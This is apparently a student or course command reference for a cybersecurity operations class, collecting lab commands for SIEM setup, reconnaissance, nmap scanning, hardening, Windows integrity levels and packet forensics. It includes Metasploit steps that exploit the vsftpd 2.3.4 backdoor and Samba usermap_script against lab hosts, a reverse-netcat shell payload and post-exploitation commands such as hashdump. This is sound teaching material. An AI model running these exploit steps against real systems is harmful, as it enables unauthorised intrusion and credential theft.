#commands #cheat-sheet #kali #nmap #metasploit #wazuh #icacls #tcpdump #ufw #linux #windows

This comprehensive command reference consolidates every terminal command, tool syntax, shell option, and script execution parameter contained across the **INFO 3612: Cybersecurity Operations and Incident Management** lecture series and laboratory modules (Labs 1–10).

---

## 1. Environment Setup & Linux System Basics
Commands used for basic network checks, directory management, system updates, and dependency management.

```bash
# Verify network interface IP configuration
ip a

# Check reachability to a target IP address (send 2 or 4 ICMP echo requests)
ping -c 2 192.168.56.101
ping -c 4 192.168.56.102

# Display current date and timestamp (used for lab report headers)
date

# Elevate privileges to root interactive shell
sudo bash

# Create directory structure for lab evidence and scans
mkdir week6/scans
mkdir week6/exploits
mkdir week6/evidence
cd week6

# Update local package repository lists
sudo apt update

# Install VMware tools for clipboard/display integration
sudo apt install open-vm-tools open-vm-tools-desktop -y

# Install cURL binary utility
sudo apt install curl -y

# Install high-speed Masscan port scanner
sudo apt install masscan -y
```

---

## 2. Security Operations & SIEM Deployment (Wazuh)
Commands used in **Lab #2** to deploy and configure the Wazuh open-source SIEM and XDR platform.

```bash
# Elevate shell to root
sudo bash

# Update system package repositories and install curl
apt update && apt install -y curl

# Download and run the automated Wazuh single-node installation assistant
curl -sO https://packages.wazuh.com/4.14/wazuh-install.sh && sudo bash ./wazuh-install.sh -a -i
```
*Note: Default web interface operates on HTTPS Port 443 with username `admin`.*

---

## 3. Passive Reconnaissance & OSINT Tools
Commands and search operators used in **Lab #3** and **Search Engine Dorking** for information gathering.

### Search Engine Dorking Syntax
- `site:target.com`: Restrict search results to a specific domain.
- `filetype:pdf` / `filetype:xls`: Filter exposed file types.
- `inurl:admin` / `inurl:login`: Search for specific terms within the URL path.
- `intitle:"index of"`: Find unindexed directory listings exposing server directories.

### OSINT CLI Utilities
```bash
# Gather subdomains, email addresses, and virtual hosts via Google search engine
theharvester -d example.com -b google

# Inspect underlying web server technologies and headers
whatweb http://192.168.56.102

# Brute-force web server directories using standard wordlists
gobuster dir -u http://192.168.56.102 -w /usr/share/wordlists/dirb/common.txt
```

---

## 4. Service Banner Grabbing & Interrogation
Commands used in **Lab #5** to probe listening ports and extract exact software versions.

```bash
# 1. cURL HTTP Header Banner Interrogation
curl -I http://192.168.56.102
curl -v http://192.168.56.102

# 2. Netcat Manual Banner Grabbing & SMTP User Verification
nc -nv 192.168.56.102 80
nc -nv 192.168.56.102 25
# SMTP Command inside session: VRFY root

# 3. Custom Python Banner Grabber Script Execution
python3 banner_grabber.py 192.168.56.102 21

# 4. Nmap Automated Banner Scripting
sudo nmap --script=banner 192.168.56.101 -p 21,22,25,80
```

---

## 5. Active Network Scanning & Nmap Probing
Commands used in **Lab #4** and **Lab #5** for host discovery, port scanning, OS fingerprinting, and script scanning.

### Host Discovery (Ping Sweep)
```bash
# Perform host discovery ping sweep across a /24 subnet without scanning ports
nmap -sn 192.168.56.0/24
```

### Port Scanning Fundamentals
```bash
# TCP SYN Stealth Scan (Fast, requires root/sudo privileges)
sudo nmap -sS 192.168.56.101

# UDP Port Scan targeting specific services (DNS, TFTP, NTP, NetBIOS, SNMP)
sudo nmap -sU -p 53,69,123,161,137,138,139 192.168.56.101

# Full 65,535 TCP port scan using Masscan at 1,000 packets per second
sudo masscan 192.168.56.101 -p1-65535 --rate=1000

# Scan all 65,535 ports with Nmap and aggressive timing (-T4)
sudo nmap -sV -p- -T4 -oN scans/all_ports.txt 192.168.56.101
```

### Service Version & OS Fingerprinting
```bash
# Service version detection with maximum probe intensity (level 9)
sudo nmap -sV --version-intensity 9 192.168.56.101

# Aggressive operating system detection and guessing
sudo nmap -O --osscan-guess 192.168.56.101
```

### Nmap Scripting Engine (NSE) & Vulnerability Auditing
```bash
# Run default NSE informational scripts with verbose output
sudo nmap -sC -v 192.168.56.101

# Run HTTP enumeration script to discover web application directories
sudo nmap --script=http-enum 192.168.56.101

# Run automated vulnerability audit script and save results to file
sudo nmap --script=vuln 192.168.56.101

# Combined comprehensive version and vulnerability scan with saved file output
sudo nmap -sV -sC --script vuln -oN scans/vuln_scan.txt 192.168.56.101

# Combined stealth SYN scan, version detection, OS detection, and triple-format output
sudo nmap -sS -sV -O -oA scans/metasploitable_full 192.168.56.102
```

---

## 6. Vulnerability Research & Exploitation Frameworks
Commands used in **Lab #6** and **Lab #7** for querying Exploit-DB and executing payloads via Metasploit.

### Searchsploit Offline Exploit Queries
```bash
# Search local Exploit-DB archive for specific software versions
searchsploit vsftpd 2.3.4
searchsploit Apache 2.4.41
searchsploit samba usermap
```

### Metasploit Framework (`msfconsole`) Console Workflows
```bash
# Launch Metasploit Framework in quiet mode (hides banner)
sudo msfconsole -q

# Search for exploit modules inside msfconsole
msf6 > search vsftpd 2.3.4
msf6 > search samba usermap
msf6 > search ms17_010

# Configure and execute VSFTPD 2.3.4 Backdoor Exploit
msf6 > use exploit/unix/ftp/vsftpd_234_backdoor
msf6 exploit(unix/ftp/vsftpd_234_backdoor) > show options
msf6 exploit(unix/ftp/vsftpd_234_backdoor) > set RHOSTS 192.168.56.101
msf6 exploit(unix/ftp/vsftpd_234_backdoor) > set LHOST 192.168.56.102
msf6 exploit(unix/ftp/vsftpd_234_backdoor) > exploit

# Configure and execute Samba usermap_script (CVE-2007-2447)
msf6 > use exploit/multi/samba/usermap_script
msf6 exploit(multi/samba/usermap_script) > show options
msf6 exploit(multi/samba/usermap_script) > set RHOSTS 192.168.56.101
msf6 exploit(multi/samba/usermap_script) > set LHOST 192.168.56.102

# Swap payload to Netcat reverse shell
msf6 exploit(multi/samba/usermap_script) > set payload cmd/unix/reverse_netcat
msf6 exploit(multi/samba/usermap_script) > exploit
```

---

## 7. Post-Exploitation & Privileged Shell Commands
Commands executed inside an interactive compromise session (**Lab #6** & **Lab #7**).

### Linux Post-Exploitation Commands
```bash
# System verification & identity proof
id
whoami
hostname
uname -a

# Check allowed administrative sudo privileges
sudo -l

# Interactive directory navigation & session control
pwd
ls -l
ps
hashdump
shell
```

### Windows Post-Exploitation Commands
```cmd
:: Display assigned security privileges for current user token
whoami /priv

:: Display comprehensive OS details, hardware specs, and hotfix patch levels
systeminfo

:: List user accounts on local machine
net user

:: List user accounts holding full local administrative privileges
net localgroup administrators
```

---

## 8. System Hardening & Defensive Control Commands
Commands used in **Lab #8** for attack surface reduction, service management, and host firewalls.

### Socket Auditing & Service Removal
```bash
# Audit listening TCP and UDP sockets along with process names and PIDs
sudo ss -tulnp

# Immediately shut down Samba service daemons (Ports 139 & 445)
sudo service samba stop

# Remove Samba system startup links to permanently disable on boot
sudo update-rc.d -f samba remove
```

### Uncomplicated Firewall (UFW) Configuration
```bash
# Set default firewall policy to deny all incoming traffic
sudo ufw default deny incoming

# Set default firewall policy to allow all outgoing traffic
sudo ufw default allow outgoing

# Allow incoming SSH administrative traffic on TCP Port 22
sudo ufw allow 22/tcp

# Enable firewall enforcement
sudo ufw enable
```

### Legacy SSH Administration
```bash
# Connect to legacy SSH servers requiring older host key algorithms (RSA)
ssh -oHostKeyAlgorithms=+ssh-rsa msfadmin@192.168.56.101
```

---

## 9. Windows Mandatory Access Control (MIC) & Integrity Commands
Commands used in **Lab #9** to inspect DACLs and demonstrate the Windows "No Write Up" rule.

### Process & File Integrity Inspection
```cmd
:: Inspect process integrity level and group membership SIDs
whoami /groups | findstr "Mandatory Label"

:: Create lab directory and test file
mkdir C:\MAC_Lab
echo "Test Data" > C:\MAC_Lab\medium_file.txt

:: View ACLs and integrity levels of file
icacls C:\MAC_Lab\medium_file.txt

:: Create subfolder and explicitly enforce Low Integrity Level with Object/Container Inheritance
mkdir C:\MAC_Lab\LowFolder
icacls C:\MAC_Lab\LowFolder /setintegritylevel "(OI)(CI)Low"
icacls C:\MAC_Lab\LowFolder

:: Copy system prompt shell and lower process integrity level to Low
copy C:\Windows\System32\cmd.exe C:\MAC_Lab\lowcmd.exe
icacls C:\MAC_Lab\lowcmd.exe /setintegritylevel Low
```

### PowerShell User Creation & Privilege Execution
```powershell
# Create standard local user account
New-LocalUser -Name "LabUser" -Description "Standard user for MAC Lab testing" -NoPassword

# Assign secure string password to LabUser account
$Password = ConvertTo-SecureString "Password123!" -AsPlainText -Force
Set-LocalUser -Name "LabUser" -Password $Password

# Launch low-integrity executable under LabUser context
cd C:\MAC_Lab
runas /user:LabUser lowcmd.exe
```

---

## 10. Network Traffic Analysis & Forensics Commands
Commands used in **Lab #10** and **Week 10** for packet inspection and evidence hashing.

### Network Packet Capture (`tcpdump`)
```bash
# Read saved PCAP file without resolving IP addresses (-n) or port names (-n)
tcpdump -nn -r forensics-lab.pcap

# Capture live traffic on interface eth0 and write raw packets to file
tcpdump -i eth0 -w incident.pcap
```

### Evidence Hashing & Verification
```bash
# Compute SHA-256 cryptographic hash of disk image or file to verify evidence integrity
sha256sum forensics-lab.pcap
```
